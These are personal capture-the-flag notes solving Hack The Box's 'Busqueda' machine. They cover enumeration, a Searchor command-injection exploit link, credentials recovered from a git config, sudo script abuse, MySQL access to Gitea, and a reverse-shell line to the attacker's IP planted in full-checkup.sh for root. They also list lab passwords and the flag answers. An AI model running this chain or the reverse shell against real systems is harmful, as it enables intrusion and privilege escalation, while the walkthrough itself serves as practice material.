# Hack The Box - Easy - Basqueda

## ENUMERATION

- Command: sudo nmap searcher.htb -sT -sV -sC -O -p- -oN nmap-tcp-scan.txt


- Command: ffuf -u http://searcher.htb/FUZZ -w /usr/share/seclists/Discovery/Web-Content/raft-large-directories-lowercase.txt -H "Host: searcher.htb" -ac -v -o ffuf-dir-enum.txt -of md

## USERS CREDENTIALS

svc : jh1usoih2bkjaspwe92

cody : jh1usoih2bkjaspwe92

root : jI86kGUuj87guWr3RyF ( MYSQL )

gitea: yuiu1hoiu4i5ho1uh ( MYSQL)

## Initial Access


So when we acces the site we can see that it's run by Searchor 2.4.0.

After a google search we can find the following repository:

- Repository: https://github.com/nikn0laty/Exploit-for-Searchor-2.4.0-Arbitrary-CMD-Injection


## User Flag

- Command: cd ~ && ls

- Command: cat user.txt

- Answer: e4b9cdb109c842719943b7cc442630b9

## Horizontal Privilage Escalation

- Command: cd - && ls -al

- Command: cd .git && cat config

url = http://cody:jh1usoih2bkjaspwe92@gitea.searcher.htb/cody/Searcher_site.git


So I tried sudo -l with the svc user and it turns out that svc == cody becuase I checked the .gitconfig and the user was cody.

## Privilage Escalation

- Command: sudo -l

We can use the password now and we get the following output.

Matching Defaults entries for svc on busqueda:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin,
    use_pty

User svc may run the following commands on busqueda:
    (root) /usr/bin/python3 /opt/scripts/system-checkup.py *


-rwx--x--x 1 root root 1903 Dec 24  2022 /opt/scripts/system-checkup.py

- Command ( TARGET ): sudo python3 /opt/scripts/system-checkup.py *

Usage: /opt/scripts/system-checkup.py <action> (arg1) (arg2)

     docker-ps     : List running docker containers
     docker-inspect : Inpect a certain docker container
     full-checkup  : Run a full system checkup


- Command ( TARGET ): sudo python3 /opt/scripts/system-checkup.py docker-ps

- Command ( TARGET ): sudo python3 /opt/scripts/system-checkup.py docker-inspect --format='{{println "HACKED"}}' mysql_db

- Command: mysql -u gitea -p'yuiu1hoiu4i5ho1uh' -h 127.0.0.1 gitea

- Command: SHOW DATABASES;

+--------------------+
| Database           |
+--------------------+
| gitea              |
| information_schema |
| performance_schema |
+--------------------+
3 rows in set (0.00 sec)


- Command: USE gitea;

- Command: SHOW tables;

+---------------------------+
| Tables_in_gitea           |
+---------------------------+
| access                    |
| access_token              |
| action                    |
| app_state                 |
| attachment                |
| badge                     |
| collaboration             |
| comment                   |
| commit_status             |
| commit_status_index       |
| deleted_branch            |
| deploy_key                |
| email_address             |
| email_hash                |
| external_login_user       |
| follow                    |
| foreign_reference         |
| gpg_key                   |
| gpg_key_import            |
| hook_task                 |
| issue                     |
| issue_assignees           |
| issue_content_history     |
| issue_dependency          |
| issue_index               |
| issue_label               |
| issue_user                |
| issue_watch               |
| label                     |
| language_stat             |
| lfs_lock                  |
| lfs_meta_object           |
| login_source              |
| milestone                 |
| mirror                    |
| notice                    |
| notification              |
| oauth2_application        |
| oauth2_authorization_code |
| oauth2_grant              |
| org_user                  |
| package                   |
| package_blob              |
| package_blob_upload       |
| package_file              |
| package_property          |
| package_version           |
| project                   |
| project_board             |
| project_issue             |
| protected_branch          |
| protected_tag             |
| public_key                |
| pull_auto_merge           |
| pull_request              |
| push_mirror               |
| reaction                  |
| release                   |
| renamed_branch            |
| repo_archiver             |
| repo_indexer_status       |
| repo_redirect             |
| repo_topic                |
| repo_transfer             |
| repo_unit                 |
| repository                |
| review                    |
| review_state              |
| session                   |
| star                      |
| stopwatch                 |
| system_setting            |
| task                      |
| team                      |
| team_invite               |
| team_repo                 |
| team_unit                 |
| team_user                 |
| topic                     |
| tracked_time              |
| two_factor                |
| upload                    |
| user                      |
| user_badge                |
| user_open_id              |
| user_redirect             |
| user_setting              |
| version                   |
| watch                     |
| webauthn_credential       |
| webhook                   |
+---------------------------+

- Command ( TARGET ): PRAGMA user;

+--------------------------------+---------------+------+-----+---------+----------------+
| Field                          | Type          | Null | Key | Default | Extra          |
+--------------------------------+---------------+------+-----+---------+----------------+
| id                             | bigint        | NO   | PRI | NULL    | auto_increment |
| lower_name                     | varchar(255)  | NO   | UNI | NULL    |                |
| name                           | varchar(255)  | NO   | UNI | NULL    |                |
| full_name                      | varchar(255)  | YES  |     | NULL    |                |
| email                          | varchar(255)  | NO   |     | NULL    |                |
| keep_email_private             | tinyint(1)    | YES  |     | NULL    |                |
| email_notifications_preference | varchar(20)   | NO   |     | enabled |                |
| passwd                         | varchar(255)  | NO   |     | NULL    |                |
| passwd_hash_algo               | varchar(255)  | NO   |     | argon2  |                |
| must_change_password           | tinyint(1)    | NO   |     | 0       |                |
| login_type                     | int           | YES  |     | NULL    |                |
| login_source                   | bigint        | NO   |     | 0       |                |
| login_name                     | varchar(255)  | YES  |     | NULL    |                |
| type                           | int           | YES  |     | NULL    |                |
| location                       | varchar(255)  | YES  |     | NULL    |                |
| website                        | varchar(255)  | YES  |     | NULL    |                |
| rands                          | varchar(32)   | YES  |     | NULL    |                |
| salt                           | varchar(32)   | YES  |     | NULL    |                |
| language                       | varchar(5)    | YES  |     | NULL    |                |
| description                    | varchar(255)  | YES  |     | NULL    |                |
| created_unix                   | bigint        | YES  | MUL | NULL    |                |
| updated_unix                   | bigint        | YES  | MUL | NULL    |                |
| last_login_unix                | bigint        | YES  | MUL | NULL    |                |
| last_repo_visibility           | tinyint(1)    | YES  |     | NULL    |                |
| max_repo_creation              | int           | NO   |     | -1      |                |
| is_active                      | tinyint(1)    | YES  | MUL | NULL    |                |
| is_admin                       | tinyint(1)    | YES  |     | NULL    |                |
| is_restricted                  | tinyint(1)    | NO   |     | 0       |                |
| allow_git_hook                 | tinyint(1)    | YES  |     | NULL    |                |
| allow_import_local             | tinyint(1)    | YES  |     | NULL    |                |
| allow_create_organization      | tinyint(1)    | YES  |     | 1       |                |
| prohibit_login                 | tinyint(1)    | NO   |     | 0       |                |
| avatar                         | varchar(2048) | NO   |     | NULL    |                |
| avatar_email                   | varchar(255)  | NO   |     | NULL    |                |
| use_custom_avatar              | tinyint(1)    | YES  |     | NULL    |                |
| num_followers                  | int           | YES  |     | NULL    |                |
| num_following                  | int           | NO   |     | 0       |                |
| num_stars                      | int           | YES  |     | NULL    |                |
| num_repos                      | int           | YES  |     | NULL    |                |
| num_teams                      | int           | YES  |     | NULL    |                |
| num_members                    | int           | YES  |     | NULL    |                |
| visibility                     | int           | NO   |     | 0       |                |
| repo_admin_change_team_access  | tinyint(1)    | NO   |     | 0       |                |
| diff_view_style                | varchar(255)  | NO   |     |         |                |
| theme                          | varchar(255)  | NO   |     |         |                |
| keep_activity_private          | tinyint(1)    | NO   |     | 0       |                |
+--------------------------------+---------------+------+-----+---------+----------------+



- Administrator Hash ( pbkdf2 ): ba598d99c2202491d36ecf13d5c28b74e2738b07286edc7388a2fc870196f6c4da6565ad9ff68b1d28a31eeedb1554b5dcc2

- Administrator Salt: a378d3f64143b284f104c926b8b49dfb

mysql -u root -p'jI86kGUuj87guWr3RyF' -h 127.0.0.1 gitea


- Command:  UPDATE user SET is_admin=1 WHERE name='cody';

- Command: cd /tmp

- Command: echo '#!/bin/bash' > full-checkup.sh

- Command: echo 'bash -i >& /dev/tcp/10.10.16.144/4444 0>&1' >> full-checkup.sh

- Command: chmod +x full-checkup.sh

- Command: sudo /usr/bin/python3 /opt/scripts/system-checkup.py full-checkup

## Root Flag

- Answer: 15d91a4db3a06933d96382ef6b8b0969